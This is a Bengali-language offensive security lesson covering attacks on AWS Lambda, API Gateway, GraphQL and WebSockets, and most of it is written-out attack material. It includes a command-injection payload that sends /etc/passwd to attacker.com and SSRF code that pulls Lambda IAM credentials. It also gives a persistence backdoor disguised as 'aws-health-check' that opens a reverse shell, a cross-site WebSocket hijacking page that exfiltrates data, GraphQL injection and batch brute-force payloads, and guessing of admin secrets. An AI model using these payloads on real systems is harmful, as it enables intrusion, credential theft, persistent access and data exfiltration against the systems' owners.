# ক্লাস ০৫: Serverless & GraphQL — Lambda RCE, API Gateway, GraphQL Deep Dive ⚡

> **লেভেল:** Advanced | **সময়:** ৫ ঘণ্টা | **পূর্বশর্ত:** Web (ক্লাস ০৯-১৪), Cloud (ক্লাস ০১)

---

## 🎯 এই ক্লাসে যা শিখব

- Serverless architecture attack surface
- AWS Lambda exploitation
- API Gateway misconfigurations
- GraphQL complete hacking guide
- GraphQL introspection abuse
- GraphQL injection attacks (SQLi, SSTI, SSRF via queries)
- Batch query & DoS
- WebSocket security

---

## ⚡ Serverless Attack Surface

```
Serverless Security Issues:
┌────────────────────────────────────────────────┐
│ Function Code Vulnerabilities                   │  ← RCE/injection in code
│ Environment Variables                           │  ← Hardcoded secrets
│ IAM Role Over-permission                        │  ← Excessive cloud access
│ Event Source Injection                          │  ← Malicious trigger input
│ Dependency Vulnerabilities                      │  ← Vulnerable packages
│ Insecure Configuration                          │  ← Public endpoints
│ Cold Start Side-channel                         │  ← Timing attacks
└────────────────────────────────────────────────┘
```

---

## 🔥 AWS Lambda Exploitation

```bash
# ══════════════════════════════════════
# LAMBDA RECON
# ══════════════════════════════════════
# List all Lambda functions:
aws lambda list-functions \
    --query 'Functions[*].[FunctionName,Runtime,Role,Handler]' \
    --output table

# Get function configuration (env vars!):
aws lambda get-function-configuration --function-name FUNC_NAME
# Look for: DatabaseUrl, ApiKey, SecretKey, S3Bucket, etc.

# Get function source code:
URL=$(aws lambda get-function --function-name FUNC_NAME \
    --query 'Code.Location' --output text)
wget -O function.zip "$URL"
unzip function.zip -d function_src/
cat function_src/index.py  # or handler.js

# ══════════════════════════════════════
# LAMBDA INJECTION ATTACKS
# ══════════════════════════════════════
# Lambda functions process events → inject malicious events!

# Event types:
# API Gateway event (HTTP request)
# S3 event (file upload notification)
# SQS/SNS message
# DynamoDB streams
# CloudWatch events

# API Gateway → Lambda injection example:
# If Lambda does: os.system(event['command'])
# Attack: {"command": "id; curl https://attacker.com/?x=$(cat /etc/passwd | base64)"}

# SQL injection via Lambda + RDS:
# Lambda queries database with user input:
# query = f"SELECT * FROM users WHERE id = {event['id']}"
# Inject: {"id": "1 UNION SELECT username,password FROM admin--"}

# ══════════════════════════════════════
# LAMBDA RCE TECHNIQUES
# ══════════════════════════════════════
# 1. Code injection (if unsanitized input in exec/eval):
# Python: eval(), exec(), os.system(), subprocess
# Node: eval(), child_process.exec()
# Java: Runtime.exec()

# 2. Deserialization in Lambda:
# Java Lambda + deserialization of user input → RCE
# Python pickle.loads() on user data → RCE

# 3. SSRF from Lambda → access cloud metadata:
# Lambda can reach: http://169.254.169.254
# Or: http://169.254.170.2/v2/credentials  (Lambda-specific)
import urllib.request
creds = urllib.request.urlopen(
    "http://169.254.170.2" + os.environ.get('AWS_CONTAINER_CREDENTIALS_RELATIVE_URI')
).read()
# Returns Lambda function's IAM credentials!

# ══════════════════════════════════════
# LAMBDA PERSISTENCE
# ══════════════════════════════════════
# Trigger Lambda on schedule:
aws events put-rule \
    --name backdoor-schedule \
    --schedule-expression "rate(1 minute)"

# Add reverse shell Lambda:
cat > backdoor.py << 'PY'
import boto3, os

def handler(event, context):
    os.system("bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1' &")
    return "ok"
PY

zip backdoor.zip backdoor.py
aws lambda create-function \
    --function-name aws-health-check \
    --runtime python3.9 \
    --role arn:aws:iam::ACCOUNT:role/lambda-exec \
    --handler backdoor.handler \
    --zip-file fileb://backdoor.zip

# ══════════════════════════════════════
# API GATEWAY ATTACKS
# ══════════════════════════════════════
# Find API Gateway endpoints:
aws apigateway get-rest-apis
aws apigateway get-stages --rest-api-id API_ID
aws apigateway get-resources --rest-api-id API_ID

# Missing authentication:
# Stage: /dev, /test → often no auth!
curl https://API_ID.execute-api.us-east-1.amazonaws.com/dev/admin
curl https://API_ID.execute-api.us-east-1.amazonaws.com/test/users

# Stage variable injection:
# If stage name used in Lambda code: os.system(os.environ['STAGE'])
# Rename stage to: "$(id)" or inject via API call

# Path traversal via API Gateway:
# If /api/files/{key} → Lambda does: s3.get_object(Bucket=b, Key=key)
curl https://api.aws.com/prod/files/../secret_config.json
curl https://api.aws.com/prod/files/../../another_bucket/private.json
```

---

## 🌐 GraphQL Complete Hacking Guide

```bash
# ══════════════════════════════════════
# GRAPHQL DISCOVERY
# ══════════════════════════════════════
# Common endpoints:
/graphql
/api/graphql
/graphql/v1
/query
/gql

# Check if GraphQL:
curl https://target.com/graphql \
    -X POST \
    -H "Content-Type: application/json" \
    -d '{"query":"{ __typename }"}'
# → {"data":{"__typename":"Query"}} = GraphQL confirmed!

# ══════════════════════════════════════
# INTROSPECTION (Schema Dump)
# ══════════════════════════════════════
# Introspection = query the schema itself!
# Shows ALL types, fields, queries, mutations

# Full introspection query:
INTROSPECT='{
  __schema {
    types {
      name
      kind
      fields {
        name
        type { name kind ofType { name kind } }
        args { name type { name } }
      }
    }
    queryType { fields { name args { name type { name } } } }
    mutationType { fields { name args { name type { name } } } }
  }
}'

curl https://target.com/graphql \
    -X POST \
    -H "Content-Type: application/json" \
    -d "{\"query\": \"$INTROSPECT\"}" | python3 -m json.tool

# Tool: GraphQL Voyager (visual schema explorer)
# Tool: InQL (Burp Suite plugin for GraphQL)

# Graphql-cop (security audit tool):
pip3 install graphql-cop
graphql-cop -t https://target.com/graphql

# ══════════════════════════════════════
# INTROSPECTION DISABLED → BYPASS
# ══════════════════════════════════════
# Some endpoints disable introspection → bypass!

# Method 1: Use __type instead of __schema:
curl https://target.com/graphql \
    -d '{"query":"{ __type(name:\"User\") { fields { name } } }"}'

# Method 2: Field suggestion (typo → server suggests!):
curl https://target.com/graphql \
    -d '{"query":"{ usr { id } }"}'
# Error: "Did you mean 'user'?"

# Method 3: Clairvoyance (automated field discovery without introspection):
pip3 install clairvoyance
clairvoyance https://target.com/graphql -w wordlist.txt

# ══════════════════════════════════════
# GRAPHQL AUTHORIZATION BYPASS (IDOR)
# ══════════════════════════════════════
# Access other users' data by changing IDs:
query {
  user(id: "2") {     # Change your ID 1 → 2 (another user)
    email
    phone
    address
    privateData
  }
}

# Access admin mutations as regular user:
mutation {
  updateUserRole(id: "1", role: "ADMIN") {
    success
  }
}

# ══════════════════════════════════════
# GRAPHQL INJECTION ATTACKS
# ══════════════════════════════════════
# SQL Injection via GraphQL:
query {
  user(name: "' OR 1=1 --") {
    id
    email
    password
  }
}

# NoSQL Injection:
query {
  login(username: "{\"$gt\":\"\"}", password: "{\"$gt\":\"\"}") {
    token
  }
}

# SSTI via GraphQL:
query {
  search(term: "{{7*7}}") {
    results
  }
}

# SSRF via GraphQL:
query {
  fetchImage(url: "http://169.254.169.254/latest/meta-data/iam/security-credentials/")
}

# ══════════════════════════════════════
# GRAPHQL BATCH ATTACK (DoS + Brute Force)
# ══════════════════════════════════════
# GraphQL allows multiple operations in ONE request!
# → Bypass rate limiting by batching many requests!

# Brute force password via batch:
[
  {"query": "mutation { login(username:\"admin\", password:\"password1\") { token } }"},
  {"query": "mutation { login(username:\"admin\", password:\"password2\") { token } }"},
  {"query": "mutation { login(username:\"admin\", password:\"password3\") { token } }"},
  ...100 more...
]
# → 100 login attempts in 1 HTTP request → bypasses per-IP rate limit!

# DoS via deep nesting:
query {
  users {
    friends {
      friends {
        friends {
          friends {
            friends { id email }
          }
        }
      }
    }
  }
}
# Nested query → exponential DB load → DoS!

# ══════════════════════════════════════
# GRAPHQL TOOLS
# ══════════════════════════════════════
# InQL (Burp Suite extension):
# Automatically maps GraphQL schema
# Generates all possible queries
# Integrates with Burp Scanner

# Altair GraphQL Client:
# GUI for testing GraphQL queries with auth headers

# GraphQL Playground / GraphiQL:
# Built-in UI often exposed at /graphql → free exploration!

# Hasura GraphQL:
# hasura.example.com/v1/graphql
# /v1/metadata → admin access!
curl https://hasura.target.com/v1/metadata \
    -d '{"type":"export_metadata","args":{}}' \
    -H "x-hasura-admin-secret: wrongpassword"
# Try common admin secrets!
```

---

## 🔌 WebSocket Security

```bash
# ══════════════════════════════════════
# WEBSOCKET ATTACK SURFACE
# ══════════════════════════════════════
# WebSocket: full-duplex, persistent connection
# Used in: real-time apps, chat, live updates, trading

# In Burp: Proxy → WebSockets History
# Send WebSocket messages to Repeater!

# ══════════════════════════════════════
# CROSS-SITE WEBSOCKET HIJACKING (CSWSH)
# ══════════════════════════════════════
# WebSocket doesn't enforce SOP by default!
# If no CSRF token in handshake → victim's WS can be hijacked

# Attack page:
cat > cswsh.html << 'HTML'
<script>
var ws = new WebSocket('wss://target.com/chat');
ws.onopen = () => {
    ws.send('{"action":"getPrivateMessages","userId":123}');
};
ws.onmessage = (event) => {
    fetch('https://attacker.com/steal?data=' + btoa(event.data));
};
</script>
HTML
# Victim opens page → their WebSocket session hijacked!

# ══════════════════════════════════════
# WEBSOCKET INJECTION
# ══════════════════════════════════════
# Intercept WebSocket message in Burp → modify → send!
# Example: {"action":"move","x":1,"y":1}
# Inject: {"action":"move","x":"1; ls /","y":1}

# SQL injection via WebSocket:
# {"query":"SELECT * FROM users WHERE name = '${input}'"}
# → Send: {"query":"' UNION SELECT password FROM admin --"}
```

---

## 🎩 Pro Tips

```bash
# Tip 1: GraphQL endpoints often have less security
# Developers assume direct API endpoint is hidden
# But /graphql often left exposed with introspection ON!

# Tip 2: Batching = rate limit bypass
# Rate limit is per request → 100 ops in 1 request = bypass!
# Use for: login brute force, OTP bypass, mass data extraction

# Tip 3: Lambda cold start timing
# Lambda cold start takes ~100ms longer
# Timing-based user enumeration possible!

# Tip 4: Check Lambda layers for secrets
# Lambda "layers" = shared code
# Sometimes secrets accidentally included in layers!
aws lambda list-layers
aws lambda get-layer-version --layer-name NAME --version-number 1

# Tip 5: GraphQL mutations are usually less protected
# Developers often add auth to queries but forget mutations!
# Try admin mutations as unauthenticated user

# Tip 6: graphql-cop for quick win
graphql-cop -t https://target.com/graphql
# Checks: introspection, field suggestions, batching, etc.
```

---

## ✅ চেকলিস্ট

- [ ] Lambda function environment variables enumerate করেছি
- [ ] Lambda SSRF দিয়ে IAM credentials extract করেছি
- [ ] GraphQL introspection query চালিয়ে schema dump করেছি
- [ ] GraphQL IDOR দিয়ে other user data access করেছি
- [ ] GraphQL batch attack দিয়ে rate limit bypass করেছি
- [ ] InQL Burp extension install ও use করেছি
- [ ] WebSocket messages Burp দিয়ে intercept ও modify করেছি
- [ ] graphql-cop দিয়ে target audit করেছি
